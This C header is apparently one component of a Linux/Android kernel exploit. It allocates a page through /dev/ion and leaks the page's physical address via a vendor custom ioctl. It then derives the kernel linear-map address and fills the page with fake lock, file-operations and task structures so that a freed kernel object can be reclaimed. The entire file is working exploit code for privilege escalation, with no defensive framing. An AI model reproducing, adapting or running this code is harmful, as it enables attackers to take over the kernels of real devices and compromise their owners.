#ifndef GL_ION_H
#define GL_ION_H

#include <fcntl.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <unistd.h>

#include "gl_log.h"

#define ION_IOC_ALLOC 0xc0144900u
#define ION_IOC_SHARE 0xc0084904u
#define ION_IOC_CUSTOM 0xc0084906u
#define ION_PHYS_CMD 8u
#define ION_HEAP_SYSTEM 1u
#define ION_FLAG_CACHED 1u
#define ION_MIN_PHYS 0x100000u
#define ION_LINEAR_MAP_BASE 0xffffffc000000000ull

struct gl_ion_allocation_data {
    uint32_t len;
    uint32_t align;
    uint32_t heap_id_mask;
    uint32_t flags;
    int32_t handle;
};

struct gl_ion_fd_data {
    int32_t handle;
    int32_t fd;
};

struct gl_ion_custom_data {
    uint32_t cmd;
    uint32_t arg;
};

struct gl_meson_phys_data {
    int32_t fd;
    uint32_t phys;
    uint32_t size;
};

static int g_ion_fd = -1;
static int g_ion_dmabuf_fd = -1;
static uint8_t *g_ion_page;
static gl_word g_ion_page_base;

static int ion_fops_witness(unsigned off, gl_word value) {
    if (!g_ion_page || RECLAIM_FOPS_OFF + off > KS_PAGE - GL_WORD)
        return -1;
    gl_word seen;
    memcpy(&seen, g_ion_page + RECLAIM_FOPS_OFF + off, sizeof(seen));
    return seen == value ? 0 : -1;
}

static int gl_ion_prepare_page(void) {
    if (MM_SLAB_SIZE > KS_PAGE) {
        bad("profile slab size %u exceeds the ion page %u", MM_SLAB_SIZE, KS_PAGE);
        return 0;
    }
    int ion = open("/dev/ion", O_RDWR | O_CLOEXEC);
    if (ion < 0) {
        bad("cannot open /dev/ion, errno %d", errno);
        return 0;
    }
    struct gl_ion_allocation_data alloc;
    memset(&alloc, 0, sizeof(alloc));
    alloc.len = KS_PAGE;
    alloc.align = KS_PAGE;
    alloc.heap_id_mask = ION_HEAP_SYSTEM;
    alloc.flags = ION_FLAG_CACHED;
    alloc.handle = -1;
    if (ioctl(ion, ION_IOC_ALLOC, &alloc)) {
        bad("ion alloc refused, errno %d", errno);
        close(ion);
        return 0;
    }
    struct gl_ion_fd_data share;
    memset(&share, 0, sizeof(share));
    share.handle = alloc.handle;
    share.fd = -1;
    if (ioctl(ion, ION_IOC_SHARE, &share) || share.fd < 0) {
        bad("ion share refused, errno %d", errno);
        close(ion);
        return 0;
    }
    struct gl_meson_phys_data phys_data;
    memset(&phys_data, 0, sizeof(phys_data));
    phys_data.fd = share.fd;
    struct gl_ion_custom_data custom;
    custom.cmd = ION_PHYS_CMD;
    custom.arg = (uint32_t)(uintptr_t)&phys_data;
    if (ioctl(ion, ION_IOC_CUSTOM, &custom)) {
        bad("ion phys query refused, errno %d", errno);
        close(share.fd);
        close(ion);
        return 0;
    }
    if ((phys_data.phys & (KS_PAGE - 1u)) || phys_data.size != KS_PAGE ||
        phys_data.phys < ION_MIN_PHYS) {
        bad("ion phys 0x%08x size %u is not a usable page", phys_data.phys, phys_data.size);
        close(share.fd);
        close(ion);
        return 0;
    }
    uint8_t *page = mmap(0, KS_PAGE, PROT_READ | PROT_WRITE, MAP_SHARED, share.fd, 0);
    if (page == MAP_FAILED) {
        bad("cannot map the ion page, errno %d", errno);
        close(share.fd);
        close(ion);
        return 0;
    }
    g_ion_fd = ion;
    g_ion_dmabuf_fd = share.fd;
    g_ion_page = page;
    g_ion_page_base = (gl_word)(ION_LINEAR_MAP_BASE | phys_data.phys);
    g_fake_lock = g_ion_page_base + RECLAIM_LOCK_OFF;
    g_fake_fops = g_ion_page_base + RECLAIM_FOPS_OFF;
    g_fake_task = g_ion_page_base + RECLAIM_TASK_OFF;
    fill_reclaim_payload(page, g_ion_page_base);
    g_fops_witness = ion_fops_witness;
    info("ion page phys 0x%08x, kernel alias 0x%llx", phys_data.phys, GL_A(g_ion_page_base));
    return 1;
}

#endif
